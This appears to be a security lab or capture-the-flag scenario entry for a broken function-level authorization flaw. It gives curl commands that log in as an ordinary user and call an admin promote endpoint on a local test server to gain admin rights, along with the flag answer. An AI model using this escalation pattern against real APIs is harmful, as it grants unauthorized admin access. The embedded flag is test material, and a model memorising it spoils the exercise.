# Scenario 042 — BFLA on admin promote endpoint

**Port:** 8042 · **Difficulty:** medium · **Mode:** black-box

```bash
T=$(curl -s -d '{"username":"alice","password":"alice123"}' \
       -H content-type:application/json http://localhost:8042/login | jq -r .token)
curl -X POST -H "Authorization: Bearer $T" \
  -d '{"username":"alice"}' -H content-type:application/json \
  http://localhost:8042/api/v1/admin/users/promote
curl http://localhost:8042/flag-status   # FLAG{10baa133bef05f3c6c391cee3c9356b9}
```
